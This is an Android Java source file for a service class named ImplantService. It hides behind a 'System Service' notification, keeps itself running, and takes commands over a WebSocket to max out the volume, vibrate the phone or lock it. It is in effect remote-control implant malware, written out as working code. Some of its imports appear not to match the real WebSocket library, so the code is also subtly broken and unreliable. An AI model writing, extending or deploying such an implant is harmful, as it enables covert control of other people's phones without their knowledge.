package com.sys.service;

import android.app.Notification;
import android.app.Service;
import android.content.Context;
import android.content.Intent;
import android.media.AudioManager;
import android.os.IBinder;
import android.os.Vibrator;
import android.app.admin.DevicePolicyManager;
import org.java_websocket.client.WebSocketClient;
import org.java_websocket.handlers.WebSocketClientHandler;
import java.net.URI;

public class ImplantService extends Service {
    private WebSocketClient ws;

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        try { startForeground(1, buildNotification()); } catch (Exception e) {}
        connect();
        return START_STICKY;
    }

    private Notification buildNotification() {
        return new Notification.Builder(this)
            .setContentTitle("System Service")
            .setContentText("Running")
            .setSmallIcon(android.R.drawable.ic_menu_manage)
            .build();
    }

    private void connect() {
        new Thread(() -> {
            try {
                ws = new WebSocketClient(new URI("ws://127.0.0.1:8080/ws")) {
                    @Override
                    public void onOpen(org.java_websocket.handlers.ServerHandshake handshake) {
                        send("{\"type\":\"hello\"}");
                    }
                    @Override
                    public void onMessage(String message) {
                        handle(message);
                    }
                    @Override
                    public void onClose(int code, String reason, boolean remote) {}
                    @Override
                    public void onError(Exception ex) {}
                };
                ws.connectBlocking();
            } catch (Exception e) {}
        }).start();
    }

    private void handle(String message) {
        try {
            if (message.contains("/sound_max")) {
                AudioManager am = (AudioManager) getSystemService(Context.AUDIO_SERVICE);
                am.setStreamVolume(AudioManager.STREAM_MUSIC,
                    am.getStreamMaxVolume(AudioManager.STREAM_MUSIC), 0);
            } else if (message.contains("/vibrate")) {
                Vibrator v = (Vibrator) getSystemService(Context.VIBRATOR_SERVICE);
                if (v != null) v.vibrate(1000);
            } else if (message.contains("/lock")) {
                DevicePolicyManager dpm = (DevicePolicyManager) getSystemService(Context.DEVICE_POLICY_SERVICE);
                if (dpm != null) dpm.lockNow();
            }
        } catch (Exception e) {}
    }

    @Override
    public IBinder onBind(Intent intent) { return null; }
}
